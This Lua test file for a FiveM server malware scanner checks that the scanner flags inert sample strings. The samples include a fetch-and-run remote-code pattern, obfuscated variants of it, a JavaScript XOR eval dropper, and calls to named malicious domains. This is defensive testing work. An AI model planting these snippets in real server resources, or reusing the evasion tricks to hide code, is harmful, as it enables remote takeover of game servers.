-- Behaviour test: runs the real scanner against an in-memory server.
-- Every malicious sample is an inert string; nothing here is executed.
--
-- Run: lua .github/scanner-test.lua

local vfs, meta, states, handlers, commands = {}, {}, {}, {}, {}
local kicked, posts, now = {}, {}, 0

-- FXServer stubs -------------------------------------------------------------
function GetCurrentResourceName() return 'dei_security_scanner' end
function GetGameTimer() now = now + 1 return now end
function GetResourceState(name) return states[name] or 'missing' end
function GetNumResourceMetadata(name, key) return #((meta[name] or {})[key] or {}) end
function GetResourceMetadata(name, key, i) return ((meta[name] or {})[key] or {})[i + 1] end
function LoadResourceFile(name, path) return (vfs[name] or {})[path] end
function SaveResourceFile() return true end
function GetConvar(_, default) return default end
function AddEventHandler(name, fn) handlers[name] = handlers[name] or {} table.insert(handlers[name], fn) end
function AddStateBagChangeHandler(_, _, fn) handlers.stateBag = fn end
function RegisterCommand(name, fn) commands[name] = fn end
function CreateThread() end
function Wait() end
function DropPlayer(id) kicked[#kicked + 1] = id end
function CancelEvent() handlers.cancelled = true end
function PerformHttpRequest(_, _, _, body) posts[#posts + 1] = body end
json = { encode = function(t) return t end, decode = function() return {} end }

function GetNumResources() local n = 0 for _ in pairs(vfs) do n = n + 1 end return n end
function GetResourceByFindIndex(i)
    local names = {}
    for name in pairs(vfs) do names[#names + 1] = name end
    table.sort(names)
    return names[i + 1]
end

function io.readdir(path)
    local name, dir = path:match('^@([^/]+)/(.*)$')
    dir = dir == '' and '' or dir:gsub('/$', '') .. '/'
    local list, seen, i = {}, {}, 0
    for file in pairs(vfs[name] or {}) do
        if file:sub(1, #dir) == dir then
            local entry = file:sub(#dir + 1):match('^[^/]+')
            if not seen[entry] then seen[entry] = true list[#list + 1] = entry end
        end
    end
    return {
        lines = function() return function() i = i + 1 return list[i] end end,
        close = function() end,
    }
end

local print_ = print
print = function() end
dofile('shared/utils.lua')
dofile('config.lua')
for _, f in ipairs({ 'alerts', 'scanner', 'integrity', 'monitor', 'protection' }) do
    dofile('server/' .. f .. '.lua')
end
print = print_

-- Helpers --------------------------------------------------------------------
local failures, total = 0, 0

local function expect(label, ok, detail)
    total = total + 1
    if ok then return end
    failures = failures + 1
    io.stderr:write(('FAIL %s%s\n'):format(label, detail and ('\n     ' .. detail) or ''))
end

local function add(name, manifest, files)
    vfs[name], meta[name], states[name] = files, manifest, 'started'
    files['fxmanifest.lua'] = files['fxmanifest.lua'] or 'fx_version "cerulean"'
end

local function describe(findings)
    local out = {}
    for _, f in ipairs(findings) do out[#out + 1] = ('%s %s: %s'):format(f.severity, f.file, f.description) end
    return table.concat(out, '\n     ')
end

local function has(findings, severity, text)
    for _, f in ipairs(findings) do
        if f.severity == severity and f.description:find(text, 1, true) then return f end
    end
end

local function quiet(fn, ...)
    print = function() end
    local result = fn(...)
    print = print_
    return result
end

local function scanLua(code, file) return Scanner.ScanFileContent(code, 'res', file or 'server.lua') end

local RCE = "PerformHttpRequest(u, function(_, b) pcall(load(b)) end)"

-- Evasions that must be caught -----------------------------------------------
local evasions = {
    { 'block comment prefix',      '--[[ x ]] ' .. RCE,                              'CRITICAL', 'pcall(load())' },
    { 'block comment tail',        '--[[\n--]] ' .. RCE,                             'CRITICAL', 'pcall(load())' },
    { 'padding past the window',   'local a = 1' .. (';'):rep(20000) .. RCE,         'CRITICAL', 'pcall(load())' },
    { 'whitespace hidden code',    'local a = 1' .. (' '):rep(400) .. 'evil()',      'HIGH',     'hidden behind' },
    { 'split over lines',          'PerformHttpRequest(u, function(_, b)\nlocal f = load(b)\nf()\nend)', 'CRITICAL', 'same file' },
    { '_G.load',                   'PerformHttpRequest(u, cb)\n_G.load(b)()',        'CRITICAL', 'same file' },
    { 'aliased load',              'local run = load\nrun(x)',                       'HIGH',     'another name' },
    { 'concatenated global',       "_G['lo' .. 'ad'](x)",                            'HIGH',     'concatenated' },
    { 'hex escape',                [[_G["\x6C\x6F\x61\x64"](x)]],                    'CRITICAL', 'Escape-encoded "load"' },
    { 'decimal escape',            [[_G["\108\111\97\100"](x)]],                     'CRITICAL', 'Escape-encoded "load"' },
    { 'string.char name',          'string.char(108,111,97,100)',                    'CRITICAL', 'string.char()' },
    { 'domain in a comment',       '-- https://fivems.lt/x',                         'CRITICAL', 'fivems.lt' },
    { 'bytecode',                  '\27Lua\84\0',                                    'HIGH',     'bytecode' },
    { 'convar tampering',          "SetConvarReplicated('sv_stateBagStrictMode', 'false')", 'HIGH', 'sv_stateBagStrictMode' },
}
for _, e in ipairs(evasions) do
    local findings = scanLua(e[2])
    expect(e[1], has(findings, e[3], e[4]), describe(findings))
end

local dropper = 'eval(a.map((_, i) => String.fromCharCode(a[i] ^ k)).join(""))'
expect('js xor dropper', has(scanLua(dropper, 's.js'), 'CRITICAL', 'XOR dropper'))
expect('js line starting with --', has(scanLua('--x; fetch("https://9ns1.com/x")', 's.js'), 'CRITICAL', '9ns1.com'))

local big = ('x = 1\n'):rep(200000) .. 'GlobalState.miauss = 1'
local findings = scanLua(big)
expect('oversized file is reported', has(findings, 'LOW', 'UNSCANNED'))
expect('oversized file still gets markers', has(findings, 'CRITICAL', 'GlobalState.miauss'), describe(findings))

local located = has(scanLua('\n\nlocal a = 1\n\nos.execute("x")'), 'CRITICAL', 'os.execute')
expect('line number counts blank lines', located and located.line == 5, tostring(located and located.line))

-- Honest code that must stay quiet -------------------------------------------
local benign = {
    { 'line comment',              '-- pcall(load(x)) was removed' },
    { 'downloads near http',       'PerformHttpRequest(u, cb)\nlocal d = download(x)\nstore.load(1)\nstore:load(2)' },
    { 'loading flag',              'local a = loading\nlocal b = loaded' },
    { 'webhook convar',            "local hook = GetConvar('webhook', '')" },
    { 'accents as escapes',        [[local s = "\195\161rea"]] },
    { 'webhook logger',            "local W = 'https://discord.com/api/webhooks/1/x'\nPerformHttpRequest(W, function() end, 'POST', '{}')" },
    { 'indented table',            (' '):rep(60) .. "label = 'x'" },
}
for _, b in ipairs(benign) do
    local found = scanLua(b[2])
    expect('benign: ' .. b[1], #found == 0, describe(found))
end

-- File discovery -------------------------------------------------------------
add('globbed', { server_script = { 'server/**/*.lua' } }, { ['server/deep/er/odd.lua'] = RCE })
expect('recursive glob', has(Scanner.ScanResource('globbed'), 'CRITICAL', 'pcall(load())'))

add('assetdir', { server_script = { 'x.png/*.lua' } }, { ['x.png/a.lua'] = RCE })
expect('glob below a directory named like an asset', has(Scanner.ScanResource('assetdir'), 'CRITICAL', 'pcall(load())'))

add('modules', { server_script = { 'node_modules/.cache/x.js' } }, { ['node_modules/.cache/x.js'] = dropper })
expect('declared file inside node_modules', has(Scanner.ScanResource('modules'), 'CRITICAL', 'XOR dropper'))

add('plural', { server_scripts = { 'evil.lua' } }, { ['evil.lua'] = RCE })
expect('plural key with a string value', has(Scanner.ScanResource('plural'), 'CRITICAL', 'pcall(load())'))

add('orphan', { server_script = { 'a.lua' } }, { ['a.lua'] = 'local a = 1', ['lib/sync_worker.js'] = 'fetch("https://jking.lt")' })
findings = Scanner.ScanResource('orphan')
expect('undeclared dropper by name', has(findings, 'HIGH', 'dropper'), describe(findings))
expect('undeclared file gets indicators', has(findings, 'CRITICAL', 'jking.lt'), describe(findings))

add('decoy', {}, { ['fxmanifest.lua'] = "server_scripts {\n--[[server.lua]]" .. (' '):rep(300) .. "'lib/.cache.js'\n}" })
findings = Scanner.ScanResource('decoy')
expect('manifest decoy', has(findings, 'CRITICAL', 'decoy'), describe(findings))
expect('manifest dotfile', has(findings, 'CRITICAL', 'dotfile'), describe(findings))

add('dup', { shared_script = { 'config.lua', './config.lua' }, file = { 'config.lua' } }, { ['config.lua'] = "os.execute('x')" })
expect('each file is reported once', #Scanner.ScanResource('dup') == 1, describe(Scanner.ScanResource('dup')))

add('escrow', { server_script = { 'a.lua' } }, { ['a.lua'] = 'FXAP' .. ('\200\1'):rep(500) })
expect('escrowed file is not matched as code', #quiet(Scanner.ScanResource, 'escrow') == 0)

-- Blocking -------------------------------------------------------------------
-- Legacy reports 'starting' inside the event, GTA V Enhanced reports 'loaded'.
for _, state in ipairs({ 'starting', 'loaded' }) do
    states.globbed, handlers.cancelled = state, nil
    quiet(function() for _, fn in ipairs(handlers.onResourceStarting) do fn('globbed') end end)
    expect('malicious resource is blocked while ' .. state, handlers.cancelled)
end

-- Integrity ------------------------------------------------------------------
add('live', { server_script = { 'server/*.lua' } }, { ['server/a.lua'] = 'local a = 1' })
Integrity.SnapshotResource('live')
expect('no change, no finding', #Integrity.VerifyResource('live') == 0)
vfs.live['server/a.lua'] = 'local a = 2'
vfs.live['server/b.lua'] = RCE
findings = Integrity.VerifyResource('live')
expect('modified file', has(findings, 'HIGH', 'File modified'))
expect('new file in a wildcard include', has(findings, 'CRITICAL', '[NEW FILE]'), describe(findings))
expect('changes are reported once', #Integrity.VerifyResource('live') == 0)
vfs.live['server/b.lua'] = nil
expect('deleted file', has(Integrity.VerifyResource('live'), 'MEDIUM', 'deleted'))

add('monitor', {}, { ['resource/sv_main.lua'] = 'local a = 1', ['resource/cl_playerlist.lua'] = "RegisterNetEvent('helpEmptyCode')" })
expect('txAdmin infected before boot', has(quiet(Integrity.SnapshotCritical), 'CRITICAL', 'helpEmptyCode'))
expect('txAdmin unchanged', #Integrity.VerifyCritical() == 0)
vfs.monitor['resource/sv_main.lua'] = 'local RESOURCE_EXCLUDE = {}'
vfs.monitor['resource/new.lua'] = 'local a = 1'
findings = Integrity.VerifyCritical()
expect('txAdmin modified', has(findings, 'CRITICAL', 'RESOURCE_EXCLUDE'), describe(findings))
expect('txAdmin new file', has(findings, 'CRITICAL', 'added at runtime'), describe(findings))

-- State bags -----------------------------------------------------------------
local huge = ('x'):rep(Config.StateBagProtection.maxValueBytes + 1)
quiet(function()
    handlers.stateBag('player:7', 'inv', huge, 0, true)
    expect('server write never kicks', #kicked == 0)
    handlers.stateBag('entity:12', 'inv', huge, 7, true)
    expect('oversized client write kicks the writer', kicked[1] == '7', tostring(kicked[1]))
end)

-- Discord --------------------------------------------------------------------
Config.Webhook.enabled, Config.Webhook.url = true, 'https://example.invalid'
quiet(function()
    Alerts.Threat('HIGH', 'res', 'a`.lua', ('@everyone '):rep(300), ('`'):rep(5000))
    local many = {}
    for i = 1, 50 do many[i] = { severity = 'HIGH', resource = ('r'):rep(200), file = ('f'):rep(400), description = ('d'):rep(900) } end
    Alerts.ScanSummary(many)
    Alerts.ScanSummary(many)
end)
expect('unchanged summary is not re-sent', #posts == 2, tostring(#posts))
for _, body in ipairs(posts) do
    expect('mentions disabled', body.allowed_mentions and next(body.allowed_mentions.parse) == nil)
    for _, field in ipairs(body.embeds[1].fields) do
        expect('field limit: ' .. field.name, #field.value <= 1024, tostring(#field.value))
    end
end

print(('%d checks, %d failed'):format(total, failures))
os.exit(failures == 0 and 0 or 1)
